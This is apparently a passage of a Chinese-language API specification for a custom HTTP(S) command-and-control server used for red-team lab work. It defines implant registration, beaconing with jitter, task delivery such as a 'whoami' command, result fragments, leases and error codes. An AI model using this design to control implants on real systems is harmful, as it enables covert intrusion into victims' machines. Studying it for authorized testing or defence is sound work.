# 自研 HTTP(S) C2 服务端 API 契约（R-C2X-D04）

语言/运行时：Go 1.22+ 标准库 `net/http`、`crypto/tls`、`encoding/json`、`crypto/rand`（或任何支持 HTTP/1.1、HTTP/2、JSON 与 TLS 1.2/1.3 的服务端） ｜ 平台与架构：Linux/Windows 服务端，回环或隔离靶场网段 ｜ 依赖与版本：Go 1.22+、OpenSSL 3.2+（本文命令按 3.5 核对）、curl 8.x ｜ 前提与权限：仅已授权隔离靶场；服务端持有 `<AUTH_TOKEN>` 与 `<TLS_KEY>`（私钥仅服务端可读） ｜ 动作：实现 `/register`、`/poll`、`/result`、`/operator/*`、`/healthz` 与 `/ws` 的鉴权、租约、分片重组、状态码与日志 ｜ 占位符：`<C2_HOST>`、`<C2_PORT>`、`<URI>`、`<AUTH_TOKEN>`、`<TLS_CA>`、`<TLS_CERT>`、`<TLS_KEY>`、`<BEACON_INTERVAL>`、`<JITTER>`、`<MAX_FRAME>`、`<MAX_CHUNK>`、`<FRAME_ENCODING>`、`<LEASE_SECONDS>`、`<MAX_ATTEMPTS>`、`<TLS_PIN_SHA256>`、`<INSECURE>`、`<SESSION_ID>`、`<TASK_ID>` ｜ 证据状态：文档核对

本文定义自研 C2 服务端（与 `R-C2X-95`、`R-C2X-96` 及 `R-C2X-01`、`52`、`69`、`145`、`146` 配对）的 HTTP(S) API、任务租约、分片重组、表字段与 TLS 配置。信封字段与传输层帧按 [协议与帧格式约定.md](../协议与帧格式约定.md)（R-C2X-D03）固定：`v=1`，`type` ∈ `beacon`/`task`/`result`/`ack`/`error`，`sid`/`tid` 为 16 位小写十六进制（无则空串），`seq` 从 0 起，`total` ≥ 1，`enc` ∈ `utf8`/`json`/`b64`，`ts` 为 Unix 毫秒，`data` 为载荷；`result` 帧另有 `rc`（0–4，对应 D02 退出码分类）与 `err` 短码。`/register` 是唯一不使用信封的植入体端点，使用本文第 3 节的独立 JSON 对象；其余信封端点的请求/响应体都必须是 D03 信封。占位符注入、环境变量前缀 `CSKF_`、JSON 字段小写下划线、短码分类与日志格式按 [公共约定.md](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；交付格式按 [数据契约.md](../../../../../项目文档/数据契约.md)「代码卡」一节。与 D02/D03 的口径已于 2026-12-22 对齐，同步记录见第 13 节。

安全边界：仅用于已授权隔离靶场、自有进程或本地模拟环境。`a1b2c3d4e5f60718`、`0f1e2d3c4b5a6978`、`lab-win01`、`labuser`、`192.0.2.10`（RFC 5737 文档地址）均为虚构示例；不写真实地址、域名、令牌与密钥。文中的 `/register`、`/poll`、`/result` 指脚本化测试通信，不是真实资产。

## 1. 通用约定

### 1.1 基址、协议与端点总览

- 基址：`https://<C2_HOST>:<C2_PORT><URI>`；`<URI>` 默认 `/api/v1`，示例端点 `https://<C2_HOST>:<C2_PORT>/api/v1/register`。
- 同一 TLS 监听同时接受 HTTP/1.1 与 HTTP/2（ALPN `h2`、`http/1.1`）；除 `/ws` 握手限定 HTTP/1.1 外，各端点语义一致。HTTP 明文不提供。
- 所有路径都位于 `<URI>` 前缀下；`/operator/` 与植入体端点共用监听与 `Authorization: Bearer <AUTH_TOKEN>`，但路径前缀分离。
- 请求/响应 JSON 为 UTF-8（RFC 8259），无 BOM，顶层必须是对象；同一对象不得有重复键，禁止 `NaN`/`Infinity`；未知字段必须忽略。
- HTTP 消息边界由 `Content-Length` 或 `Transfer-Encoding: chunked` 决定（RFC 9112）；分块边界不等于信封分片边界。

| 端点 | 方法 | 鉴权 | 成功响应 | 用途 |
| --- | --- | --- | --- | --- |
| `<URI>/register` | POST | Bearer | 200 + 注册响应 JSON | 注册或更新会话，返回 `sid` 与生效参数 |
| `<URI>/poll` | POST | Bearer | 204（无任务）或 200 + `task` 信封 | 轮询取任务；`?wait=<秒>` 长轮询 |
| `<URI>/result` | POST | Bearer | 202 或 200 + `ack` 信封 | 回传结果，可分片 |
| `<URI>/operator/tasks` | POST | Bearer | 201 + `{"tid","state"}` | 操作端入队任务 |
| `<URI>/operator/sessions` | GET | Bearer | 200 + 会话列表 | 操作端查看会话 |
| `<URI>/operator/tasks/<TASK_ID>` | GET | Bearer | 200 + 任务状态与结果 | 操作端查看任务 |
| `<URI>/ws` | GET Upgrade | Bearer 或首帧 register | 101 Switching Protocols | WebSocket 语义映射（第 10 节） |
| `<URI>/healthz` | GET | 无 | 200 + `{"status":"ok","version":"1.0"}` | 存活检查 |

### 1.2 占位符与配置注入

| 占位符 | 类型与格式 | 默认值（D02） | D02 配置字段 / 环境变量 | 本文用途 |
| --- | --- | --- | --- | --- |
| `<C2_HOST>` | host/IP，1–253 字符 | `127.0.0.1` | `c2_host` / `CSKF_C2_HOST` | 服务端地址、证书 SAN、SNI |
| `<C2_PORT>` | uint16，1–65535 | `8443` | `c2_port` / `CSKF_C2_PORT` | HTTPS 端口 |
| `<URI>` | 以 `/` 开头，1–256 字符 | `/api/v1` | `uri` / `CSKF_URI` | 所有端点公共前缀 |
| `<AUTH_TOKEN>` | secret，16–256 字符 `[A-Za-z0-9._~-]` | 无（必填） | `auth_token` / `CSKF_AUTH_TOKEN`（禁止编译进源码） | Bearer 令牌 |
| `<TLS_CA>` | path，PEM CA 证书 | `./certs/ca.crt` | `tls_ca` / `CSKF_TLS_CA` | 客户端校验服务端链 |
| `<TLS_CERT>` | path，PEM 服务端证书 | `./certs/server.crt` | `tls_cert` / `CSKF_TLS_CERT` | 服务端监听证书 |
| `<TLS_KEY>` | path，PEM 私钥 | `./certs/server.key` | `tls_key` / `CSKF_TLS_KEY` | 服务端监听私钥 |
| `<BEACON_INTERVAL>` | uint32 秒，1–86400 | `60` | `beacon_interval` / `CSKF_BEACON_INTERVAL` | register 的 `interval` 示例值与休眠基准 |
| `<JITTER>` | int 百分比，0–90 | `20` | `jitter` / `CSKF_JITTER` | register 的 `jitter` 示例值 |
| `<MAX_FRAME>` | uint32 字节，1024–4194304（D03 硬上限） | `1048576` | `max_frame` / `CSKF_MAX_FRAME` | HTTP 请求体与单帧上限 |
| `<SESSION_ID>` | 16 位小写十六进制（线路值），或 `""` 表示无会话 | `a1b2c3d4e5f60718`（D02 默认示例） | `session_id` / `CSKF_SESSION_ID` | 会话 ID |
| `<TASK_ID>` | 16 位小写十六进制（线路值），或 `""` 表示无任务 | `0f1e2d3c4b5a6978`（D02 默认示例） | `task_id` / `CSKF_TASK_ID` | 任务 ID |

- 注入优先级按 D02：命令行 > `CSKF_<NAME>` 环境变量 > JSON 字段（小写下划线）> 编译默认宏（如 `CSKF_C2_HOST_DEFAULT`）。`<AUTH_TOKEN>` 只从环境变量或未入库配置文件读取，不写入源码、日志与示例。
- D04 使用的配置字段沿用 D02 规则：`lease_seconds`（默认 60，取值 1–3600，环境变量 `CSKF_LEASE_SECONDS`）、`max_attempts`（默认 3，取值 1–10，`CSKF_MAX_ATTEMPTS`）、`tls_pin_sha256`（默认空，64 位小写十六进制或空串，`CSKF_TLS_PIN_SHA256`）、`insecure`（默认 `false`，仅隔离靶场显式开启，`CSKF_INSECURE`）。这四项已在 D02 第 2.2 节列出（类型、默认值、范围、注入字段一致）。
- 服务端监听 `<LISTEN_HOST>:<C2_PORT>`（`listen_host`，D02 默认 `127.0.0.1`）；非回环监听只在隔离靶场使用。

### 1.3 默认参数

| 常量 | 默认值 | 可调范围 / 规则 | 说明 |
| --- | --- | --- | --- |
| 信封版本 `v` | `1` | 固定 | 其他值按 `E_VERSION` |
| `max_frame` | `1048576`（1 MiB） | 1024–4194304（D03 硬上限） | register 响应返回生效值 |
| `lease_seconds` | `60` | 1–3600 | 任务租约时长，register 响应返回生效值 |
| `max_attempts` | `3` | 1–10 | 同一任务最多投递次数，含首次 |
| `reassembly_timeout_s` | `120` | 固定 | 结果分片自首片到达起算 |
| `max_result_fragments` | `1024` | 固定 | 单任务 `total` 上限 |
| `max_result_bytes` | `67108864`（64 MiB） | 固定 | 单任务重组后载荷字节上限 |
| `long_poll_wait_max_s` | `30` | 固定 | `/poll?wait=` 上限 |
| `poll_min_gap_s` | `max(1, floor(interval / 2))` | 派生 | 同一 `sid` 两次 `/poll` 到达的最小间隔 |
| `stale_after` | `3 × interval` | 派生 | `last_seen` 超过该时长无联系即 `stale` |
| register 默认 `interval` / `jitter` | `60` / `20` | 请求省略时取 D02 默认；`interval` 1–86400、`jitter` 0–90 | 响应返回服务端生效值（原样采用合法值） |

### 1.4 鉴权

- 除 `<URI>/healthz` 与 `/ws` 的“首帧 register”模式外，所有端点要求请求头 `Authorization: Bearer <AUTH_TOKEN>`。
- 方案名 `Bearer` 按 HTTP 认证方案不区分大小写匹配，后接 1 个及以上空格与令牌；令牌按 D02 字符集 `[A-Za-z0-9._~-]`、长度 16–256 校验。缺失、空值、多个 `Authorization` 头、格式不符或令牌不匹配均返回 `401`，`WWW-Authenticate: Bearer realm="cskf"`（有令牌但不匹配时追加 `, error="invalid_token"`，RFC 6750 §3），响应体为 `error` 信封，顶层 `err="E_AUTH"`、`rc=4`，`data` 为说明字符串。
- 比较方式：分别计算配置令牌与请求令牌的 SHA-256，再对两个 32 字节摘要做恒定时间比较（`crypto/subtle.ConstantTimeCompare` 或 `hmac.Equal`），避免长度与逐字节提前返回泄露；不得先比较长度或使用普通字符串相等。
- 令牌不接受 URI 查询参数（RFC 6750 §2.3 不推荐把 Bearer 放入 URL）；查询串出现 `access_token` 一律忽略并记 `WARN` 日志（不打印值）。
- 植入体端点与 `/operator/*` 在 v1 共用同一 `<AUTH_TOKEN>`，仅靠路径前缀与操作端审计区分角色；不得把令牌以任何形式写入响应、日志或 `task`/`result` 载荷。

### 1.5 请求与响应编码

- 信封端点请求头：`Content-Type: application/json; charset=utf-8`（D03 写作 `application/json;charset=utf-8`，媒体类型参数空白等价，两者都接受；其他媒体类型返回 `400 E_TYPE`）。
- 成功响应体头：`Content-Type: application/json; charset=utf-8`；`204` 响应不得含响应体、`Content-Type` 或 `Content-Length`（RFC 9110 §15.3.5）。
- 请求体上限：`<MAX_FRAME>` 字节（服务端生效值，默认 `1048576`，硬上限 `4194304`）。按 `Content-Length` 与实际读取字节计数，超限立即返回 `413` + `error` 信封 `E_FRAME` 并关闭连接（RFC 9110 §15.5.14 允许关闭）；不得先读完整请求体再判断。
- 所有错误响应（4xx/503）使用第 1.6 节的 `error` 信封并同时设置对应 HTTP 状态码；不得用 `200` 承载错误。`/healthz` 成功响应是普通 JSON，其余全部 JSON 结构见各节。
- 服务端对 `wait=30` 的长轮询连接需设置大于 30 秒的写超时（建议 40 秒），关闭阶段向等待中的长轮询返回 `503 E_INTERNAL` 并带 `Retry-After: 1`。

### 1.6 统一错误响应格式与错误短码

错误响应体是一条 D03 第 6 节定义的 `error` 信封（不是独立 JSON 错误对象），字段固定为 `v`、`type="error"`、`sid`、`tid`、`seq=0`、`total=1`、`enc="utf8"`、`ts`（服务端 Unix 毫秒）、`rc`（0–4 分类值，必填，必须与 `err` 的分类一致）、`err`（大写短码，非 `E_OK`）、`data`（单行 UTF-8 说明字符串，≤256 字符，不含令牌原文与载荷内容）。该结构满足 D02 第 5.2 节“错误响应体为 D03 定义的 `error` 信封，顶层含 `rc` 与 `err`”。`sid` 在请求 `sid` 已知且格式合法时回显，否则 `""`；`tid` 在请求或路由中给出合法 16 位十六进制 `tid` 时回显，否则 `""`。

```json
{"v":1,"type":"error","sid":"a1b2c3d4e5f60718","tid":"","seq":0,"total":1,"enc":"utf8","ts":1797897600123,"rc":4,"err":"E_AUTH","data":"missing or invalid bearer token"}
```

| 短码 | `rc` 分类 | HTTP | 含义与触发 |
| --- | --- | --- | --- |
| `E_OK` | 0 | 200（`/poll` 无任务为 204） | 成功；`result` 帧成功时唯一允许的 `err` |
| `E_ARG` | 1 | 400 | 字段缺失或类型不符、数值越界、非法查询参数、`enc` 不支持、`data` 与 `enc` 不符、`rc`/`err` 组合不一致 |
| `E_NET` | 2 | —（客户端本地） | 植入体本地网络错误（`result` 帧 `rc=2, err=E_NET`）；服务端不返回该短码的 `error` 信封 |
| `E_VERIFY` | 3 | 400 | Base64 解码失败、摘要/签名/指纹不符、TLS 校验失败；服务端校验失败同码 |
| `E_PERM` | 4 | 401 | 权限不足：任务 `tid` 存在但属于其他 `sid`、调用方无操作权限（D02 映射 401） |
| `E_FRAME` | 3 | 413 | HTTP 请求体或单帧 `N` 超过 `<MAX_FRAME>`；流式通道长度前缀非法或 `N=0` 时断开并记 `E_FRAME`，无 HTTP 状态 |
| `E_VERSION` | 3 | 400 | 信封 `v` 缺失、非整数或不等于 1 |
| `E_TYPE` | 3 | 400 | `type` 缺失、未知或不被该端点接受；请求 `Content-Type` 不是 JSON |
| `E_JSON` | 3 | 400 | 空请求体、非 UTF-8、带 BOM、JSON 畸形、重复键、`NaN`/`Infinity`、顶层非对象 |
| `E_FRAG` | 3 | 409 | 分片 `seq`/`total` 非法（`total < 1`、`total > 1024`、`seq >= total`）、`enc=json` 且 `total > 1`、分片头部或内容冲突、累计或重组载荷超过 64 MiB、任务状态不接受结果 |
| `E_AUTH` | 4 | 401 | Bearer 缺失、格式非法、错误或已吊销；WS 首帧 register 鉴权失败 |
| `E_TIMEOUT` | 2 | 409 | 任务租约过期（`state=expired`）后收到该 `tid` 的结果；重组 120 秒超时只写入 `task.err=E_TIMEOUT` 并置 `failed`，不单独回 409 |
| `E_NOT_FOUND` | 1 | 404 | 路径/方法不存在、`sid` 未注册或已 `closed`、`tid` 不存在 |
| `E_RATE_LIMIT` | 2 | 429 | `/poll` 间隔小于 `poll_min_gap_s` 或单 IP 配额超限；带 `Retry-After`（整数秒，≥1） |
| `E_INTERNAL` | 2 | 503 | 服务端未预期错误、关闭中或依赖不可用；关闭/过载时带 `Retry-After` |

- 401 响应统一带 `WWW-Authenticate` 头（RFC 9110 §15.5.2、RFC 6750 §3）；`E_AUTH` 与 `E_PERM` 均使用 401。
- 429 带 `Retry-After` 头（RFC 6585 §4）；503 在关闭或过载时带 `Retry-After`（RFC 9110 §15.6.4）。
- 结果帧 `rc` 与 `err` 必须同属第 1.6 节同一分类：`rc=0` 仅 `E_OK`；`rc=1` 取 `E_ARG`/`E_NOT_FOUND`；`rc=2` 取 `E_NET`/`E_TIMEOUT`/`E_RATE_LIMIT`/`E_INTERNAL`；`rc=3` 取 `E_VERIFY`/`E_FRAME`/`E_JSON`/`E_VERSION`/`E_TYPE`/`E_FRAG`；`rc=4` 取 `E_PERM`/`E_AUTH`。不符合返回 `400 E_ARG`。

### 1.7 服务端日志字段

服务端日志为 JSON Lines（UTF-8 无 BOM，每行一条），字段沿用 D02 第 4 节：`ts`（RFC 3339 UTC 毫秒字符串，如 `2026-12-22T00:00:00.123Z`）、`level`（`DEBUG`/`INFO`/`WARN`/`ERROR`）、`component`（固定 `server`）、`event`（小写点分，如 `http.request`、`auth.fail`、`register.ok`、`poll.empty`、`poll.task`、`poll.rate_limit`、`result.frag`、`result.complete`、`task.expired`、`operator.enqueue`）、`session_id`（16 位十六进制或 `""`）、`task_id`（16 位十六进制或 `""`）、`rc`（0–4 分类值，与第 1.6 节一致）、`msg`（单行 ≤256 字符）；可选 `err`、`remote_addr`、`bytes`、`duration_ms` 按 D02 §4.1 省略不适用项。D04 扩展字段 `request_id`：每个 HTTP 请求（或 WS 消息）生成 16 位小写十六进制请求 ID，该请求产生的每条日志必带，不写入响应体与 `task` 载荷。

```json
{"ts":"2026-12-22T00:00:00.123Z","level":"INFO","component":"server","event":"poll.task","session_id":"a1b2c3d4e5f60718","task_id":"0f1e2d3c4b5a6978","rc":0,"msg":"task delivered","request_id":"6f3a1c2b9d4e5f70","remote_addr":"192.0.2.10:51515","bytes":186,"duration_ms":2}
```

- `remote_addr` 取 TCP 对端 `IP:端口`，不信任 `X-Forwarded-For`；不记录 `Authorization`、`<AUTH_TOKEN>`、请求体全文与结果明文，只记长度与 SHA-256 前 8 位。
- 认证失败、429、413、409 冲突、租约过期与 `expired` 后迟到的结果必须各记一条 `WARN`/`ERROR` 日志，含 `session_id`、`task_id`、`rc` 与 `err`。

## 2. 信封与传输层帧（与 D03 一致）

### 2.1 信封字段

| 字段 | JSON 类型 | 必填 | 取值约束 | 说明 |
| --- | --- | --- | --- | --- |
| `v` | 整数 | 是 | `1` | 协议版本 |
| `type` | 字符串 | 是 | `beacon`、`task`、`result`、`ack`、`error` | 信封类型；与端点不匹配返回 `E_TYPE` |
| `sid` | 字符串 | 是 | `""` 或 `^[0-9a-f]{16}$` | 会话 ID；`""` 仅允许出现在无法确定会话的 `error` 信封（注册不走信封，见第 3 节）；`task`、`result`、`ack` 必须非空 |
| `tid` | 字符串 | 是 | `""` 或 `^[0-9a-f]{16}$` | 任务 ID；无任务为空串；`task`、`result` 必须非空 |
| `seq` | 整数 | 是 | `0 <= seq < total` | 分片序号，从 0 起 |
| `total` | 整数 | 是 | `1 <= total <= 1024` | 分片总数，≥1 |
| `enc` | 字符串 | 是 | `utf8`、`json`、`b64` | 载荷编码标识，见 2.2 |
| `ts` | 整数 | 是 | Unix 毫秒，≥0 | 发送方生成时间（客户端帧为客户端时钟，服务端帧为服务端时钟）；不参与鉴权与重放判定 |
| `data` | 依 `enc` 而定 | 是 | 见 2.2 与各端点 | 载荷 |
| `rc` | 整数 | `result` 与 `error` 必填 | `0`–`4` | `type=result` 与 `type=error` 必填；0 成功、1 参数、2 网络、3 校验、4 权限；`error` 的 `rc` 必须与 `err` 同分类 |
| `err` | 字符串 | `result` 与 `error` 必填 | 第 1.6 节短码，大写 | `type=result` 必填（成功 `E_OK`）；`type=error` 必填且不得为 `E_OK`；均与 `rc` 同分类 |

### 2.2 编码、传输层帧与非法输入

- `utf8`：`data` 为 JSON 字符串，载荷字节为其 UTF-8 编码；分片切点落在 Unicode 码点边界，拼接后仍须是合法 UTF-8。
- `json`：`data` 为任意 JSON 值，载荷字节为该值的紧凑 UTF-8 JSON 序列化；只允许 `total=1`，否则 `409 E_FRAG`（按 D03 §3.3）。
- `b64`：`data` 为标准 Base64 字符串（RFC 4648 §4，字母表 `A–Z a–z 0–9 + /`，按 4 字符分组并带 `=` 填充，无空白换行）；每片独立编码和解码，解码后按 `seq` 拼接；非法 Base64 返回 `400 E_VERIFY`（按 D02“非法 Base64”归入校验类）。
- 传输层帧：4 字节大端无符号长度 `N` + `N` 字节 UTF-8 信封 JSON（D03 §2），`0 < N <= <MAX_FRAME>`；用于 TCP、命名管道与 WebSocket 二进制帧。
- HTTP 文本编码：HTTP 请求体/响应体直接是一条信封的 UTF-8 JSON，不加 4 字节前缀、不包数组；控制类响应无任务时为 `204` 且无响应体。
- 消息边界与分片：`seq`/`total` 描述信封分片；HTTP `Content-Length`/`chunked` 只描述传输边界，两者不得混用。D03 的完整校验顺序与非法帧表在流式通道适用；本文 HTTP 端点对超限、非法 JSON、错误版本/类型分别返回第 1.6 节对应短码。

## 3. `POST <URI>/register`

鉴权：`Authorization: Bearer <AUTH_TOKEN>`；请求体为独立 JSON 对象（不是 D03 信封），`Content-Type: application/json; charset=utf-8`；请求体 ≤ `<MAX_FRAME>`。

### 3.1 请求字段

| 字段 | 类型 | 必填 | 约束与默认 | 说明 |
| --- | --- | --- | --- | --- |
| `v` | 整数 | 是 | `1` | 注册对象版本 |
| `implant_id` | 字符串 | 是 | 1–64 字符，`[A-Za-z0-9._-]` | 植入体稳定标识，建议随机生成后持久化；同一 `implant_id` 复用 `sid` |
| `hostname` | 字符串 | 是 | 1–255 字符，无控制字符 | 主机名 |
| `username` | 字符串 | 是 | 1–128 字符 | 运行用户 |
| `os` | 字符串 | 是 | 1–16 字符，小写 `[a-z0-9_-]`，如 `windows`、`linux`、`macos` | 操作系统 |
| `arch` | 字符串 | 是 | 1–16 字符，小写 `[a-z0-9_-]`，如 `x86`、`x64`、`arm64` | 架构 |
| `pid` | 整数 | 是 | 1–2147483647 | 进程 ID（信息用途） |
| `interval` | 整数 | 否 | 默认 `60`，1–86400，单位秒 | 期望信标间隔；越界 `400 E_ARG`，不做钳制 |
| `jitter` | 整数 | 否 | 默认 `20`，0–90，单位百分比 | 抖动比例；越界 `400 E_ARG` |
| `public_key` | 字符串 | 否 | ≤4096 字符，标准 Base64 或空串 | 预留的会话公钥；v1 只保存不参与鉴权与密钥协商 |
| `token` | 字符串 | 仅 WS 首帧 | `<AUTH_TOKEN>` | 仅 `/ws` 首帧 register 且握手未带 `Authorization` 时必填；HTTP `/register` 忽略该字段 |

说明：`interval`、`jitter` 是客户端请求值，服务端在合法范围内采用并在响应中回显生效值；实际休眠仍由客户端按 `interval` 叠加 `±jitter%` 计算（D02 §2.2）。

请求示例（省略 HTTP 头）：

```json
{
  "v": 1,
  "implant_id": "imp-lab-0001",
  "hostname": "lab-win01",
  "username": "labuser",
  "os": "windows",
  "arch": "x64",
  "pid": 4321,
  "interval": 30,
  "jitter": 20,
  "public_key": "Q1NLRi1MQUItREVNTy1LRVk="
}
```

### 3.2 响应 200 字段

| 字段 | 类型 | 说明 |
| --- | --- | --- |
| `v` | 整数 | `1` |
| `sid` | 字符串 | 16 位小写十六进制会话 ID；8 字节 CSPRNG 随机数，插入前查重 |
| `interval` | 整数 | 服务端采用的生效间隔（秒） |
| `jitter` | 整数 | 服务端采用的生效抖动（百分比） |
| `max_frame` | 整数 | 服务端生效的请求体/帧上限（字节，默认 1048576） |
| `server_ts` | 整数 | 服务端 Unix 毫秒时间戳 |
| `lease_seconds` | 整数 | 任务租约时长（秒，默认 60） |

响应示例：

```json
{
  "v": 1,
  "sid": "a1b2c3d4e5f60718",
  "interval": 30,
  "jitter": 20,
  "max_frame": 1048576,
  "server_ts": 1797897600123,
  "lease_seconds": 60
}
```

### 3.3 重复注册与同 `implant_id` 策略

- 首次出现的 `implant_id`：分配新 `sid`，写入会话行：`first_seen=last_seen=now`、`state=active`、`last_task_seq=0`、`remote_addr` 取当前 TCP 对端，返回 `200`。
- 相同 `implant_id` 已存在且 `state` 为 `active` 或 `stale`：复用原 `sid`，用本次请求字段覆盖 `hostname`、`username`、`os`、`arch`、`pid`、`interval`、`jitter`、`public_key`（省略 `interval`/`jitter` 时按默认 60/20 覆盖），更新 `remote_addr`、`last_seen=now`，置 `state=active`，返回 `200`；已有任务队列保持不变。
- 相同 `implant_id` 已存在且 `state=closed`：同样复用原 `sid`，恢复为 `active` 并更新字段与 `last_seen=now`，记 `session.reactivated` 日志；不新建第二行。
- 不同 `implant_id` 永远不会获得同一个 `sid`；`sid` 不复用给其他 `implant_id`；并发注册同一 `implant_id` 时按 `implant_id` 串行化，两个请求都返回同一 `sid`。
- 失败分支：未带或错误令牌 `401 E_AUTH`；字段缺失/类型不符/越界 `400 E_ARG`；`v` 不为 1 `400 E_VERSION`；非 JSON 或畸形 `400 E_JSON`；非 JSON 媒体类型 `400 E_TYPE`；请求体超过 `<MAX_FRAME>` `413 E_FRAME`。

## 4. `POST <URI>/poll`

鉴权：Bearer；请求体是一条 `beacon` 信封；`sid` 必须是已注册且未 `closed` 的会话，`tid` 必须为 `""`，`seq=0`、`total=1`、`enc="json"`。

请求示例：

```json
{
  "v": 1,
  "type": "beacon",
  "sid": "a1b2c3d4e5f60718",
  "tid": "",
  "seq": 0,
  "total": 1,
  "enc": "json",
  "ts": 1797897616000,
  "data": {"status": "idle", "load": 12.5, "last_rc": 0}
}
```

`beacon.data` 字段（均为可选，未知字段忽略）：

| 字段 | 类型 | 约束 | 说明 |
| --- | --- | --- | --- |
| `status` | 字符串 | `idle` 或 `busy` | 植入体当前状态，默认 `idle` |
| `load` | 数值 | 0–100 | 负载百分比，默认 0 |
| `last_rc` | 整数 | 0–4 | 最近执行结果的 `rc`，无则省略 |
| `ack_tid` | 字符串 | `""` 或 16 位十六进制 | 最近完成的 `tid`（兼容 D03 §9 可选字段）；v1 只记日志，不改变任务状态 |

### 4.1 响应 204（无任务）

```
HTTP/1.1 204 No Content
```

无响应体、无 `Content-Type`、无 `Content-Length`。这是正常结果，不是错误。

### 4.2 响应 200（有任务）

响应体是一条 `task` 信封；v1 的任务信封始终为单分片（`seq=0`、`total=1`、`enc="json"`），`data` 为任务对象：

```json
{
  "v": 1,
  "type": "task",
  "sid": "a1b2c3d4e5f60718",
  "tid": "0f1e2d3c4b5a6978",
  "seq": 0,
  "total": 1,
  "enc": "json",
  "ts": 1797897616010,
  "data": {"command": "whoami", "args": [], "timeout_s": 30}
}
```

| `data` 字段 | 类型 | 约束 | 说明 |
| --- | --- | --- | --- |
| `command` | 字符串 | 1–128 字符，非空 | 命令名，由操作端给出 |
| `args` | 字符串数组 | 默认 `[]`；最多 32 项，每项 ≤512 字节 | 命令参数 |
| `timeout_s` | 整数 | 1–3600，默认 30 | 植入体本地执行超时（秒） |

- 选任务：取该 `sid` 下 `state=pending` 且 `created_at` 最早的任务，按第 5 节转为 `leased` 后返回；同一 `tid` 重投时 `data` 完全相同。
- 若配置允许未来多分片任务，按 D03 分片规则发送；v1 不发送多分片任务。

### 4.3 长轮询 `?wait=<秒>`

- `wait` 为整数秒，缺省 0，取值 0–30；大于 30 按 30 处理；负数、非整数或重复参数返回 `400 E_ARG`。
- `wait=0`：无待取任务立即返回 `204`。
- `wait>0`：无待取任务时在服务端等待，直到该 `sid` 入队任务（立即返回 `200` + `task` 信封）或等待满 `wait` 秒（返回 `204`）；关闭时返回 `503 E_INTERNAL`。
- 同一 `sid` 同时只允许 1 个长轮询等待者；并发第二个请求按 4.4 节最小间隔规则处理（通常 `429`）。

### 4.4 轮询最小间隔与 429

- 定义 `poll_min_gap_s = max(1, floor(interval / 2))`，`interval` 为会话生效间隔（秒）；同一 `sid` 两次 `/poll` 请求到达服务端的间隔小于 `poll_min_gap_s` 时返回 `429` + `Retry-After`（剩余等待秒数向上取整，最小 1）+ `error` 信封 `E_RATE_LIMIT`。
- `last_poll_at` 在 `/poll` 请求到达时记录（无论返回 204 还是 200），被 429 拒绝的请求不更新 `last_poll_at`；`register` 将会话的 `last_poll_at` 置 0，使注册后的第一次轮询立即允许。
- 长轮询提前返回后，下一次 `/poll` 仍按请求到达时间受同一间隔约束；客户端应按 `interval ± jitter` 休眠，不得用长轮询代替休眠。
- 示例：`interval=30` → `poll_min_gap_s=15`；两次 `/poll` 相隔不足 15 秒时第二次收到 `429`、`Retry-After` 为 1–15 秒。`interval=60` → `30` 秒。

### 4.5 错误分支

| 情形 | HTTP | 短码 |
| --- | --- | --- |
| 缺少/错误令牌、格式非法 | 401 | `E_AUTH` |
| `sid` 格式不是 16 位小写十六进制 | 400 | `E_ARG` |
| `tid` 非空或格式非法 | 400 | `E_ARG` |
| `v` 不为 1 | 400 | `E_VERSION` |
| `type` 不是 `beacon` | 400 | `E_TYPE` |
| JSON 非法、重复键、编码非 UTF-8 | 400 | `E_JSON` |
| 请求体超过 `<MAX_FRAME>` | 413 | `E_FRAME` |
| `sid` 未注册或 `closed` | 404 | `E_NOT_FOUND`（不引入 `E_SESSION`，统一用 `E_NOT_FOUND`） |
| 两次 `/poll` 间隔不足 | 429 | `E_RATE_LIMIT`（带 `Retry-After`） |
| 服务端关闭或内部错误 | 503 | `E_INTERNAL` |

## 5. 任务租约、超时重投与状态机

- 任务状态枚举：`pending`、`leased`、`delivered`、`completed`、`failed`、`expired`。
- 租约时长取会话注册时返回的 `lease_seconds`（默认 60 秒）；`max_attempts` 默认 3。每轮 `/poll` 向该 `sid` 下发任务时：`state` 置 `leased`，`attempts += 1`，`lease_expires_at = now + lease_seconds × 1000`，会话 `last_task_seq += 1`，`task` 信封的 `ts = now`。
- `attempts` 是“已投递次数”（含首次与每次重投）；`max_attempts=3` 表示最多投递 3 次。
- 租约到期检查时机：每次 `/poll`、`/result`、操作端查询前，以及周期不超过 1 秒的后台清理；`now >= lease_expires_at` 且 `state=leased` 时：若 `attempts < max_attempts`，置 `state=pending`、`lease_expires_at=0`，重新进入该 `sid` 的待取队列（按原 `created_at` 排序）；若 `attempts >= max_attempts`，置 `state=expired`、`completed_at=now`、`lease_expires_at=0`、`rc=2`、`err="E_TIMEOUT"`，记 `task.expired` 日志。
- 租约到期与分片重组超时是两套计时：任务一旦收到首个结果分片即转 `delivered`，不再受租约约束，改由 120 秒重组超时约束（第 6.5 节）。
- 任务按 `sid` 隔离：任务只能由创建它的 `sid` 取走；`expired` 后同一 `tid` 不再下发，收到其结果返回 `409 E_TIMEOUT`。

| 当前状态 | 触发事件 | 条件 | 新状态 | 副作用 |
| --- | --- | --- | --- | --- |
| `pending` | `/poll` 返回 `task` 信封 | 该 `sid` 队列存在 pending 任务 | `leased` | `attempts += 1`；`lease_expires_at = now + lease_seconds×1000`；`last_task_seq += 1` |
| `leased` | 租约到期且 `attempts < max_attempts` | `now >= lease_expires_at` | `pending` | `lease_expires_at = 0`；按原 `created_at` 重新入队（下次投递时 `attempts` 再加 1） |
| `leased` | 租约到期且 `attempts >= max_attempts` | `now >= lease_expires_at` | `expired` | `completed_at = now`；`lease_expires_at = 0`；`rc = 2`；`err = "E_TIMEOUT"`；记日志 |
| `leased` | 收到该 `tid` 的首个合法 `result` 分片（含 `total=1`） | 分片校验通过 | `delivered` | `delivered_at = now`；`lease_expires_at = 0`；建立重组缓冲 |
| `delivered` | 收齐 `0..total-1` 全部分片 | `rc=0` 且 `err="E_OK"` | `completed` | `completed_at = now`；写入 `result_bytes`、`result_sha256` 与结果载荷；回 200 `ack` |
| `delivered` | 收齐全部分片 | `rc!=0` 或 `err!="E_OK"` | `failed` | `completed_at = now`；记录 `rc`、`err`、`result_bytes`、`result_sha256`；仍回 200 `ack` |
| `delivered` | 重组超时 120 秒未收齐 | 自首片到达起满 120 秒 | `failed` | 删除重组缓冲；`completed_at = now`；`rc = 2`；`err = "E_TIMEOUT"`；结果不完整不保存 |
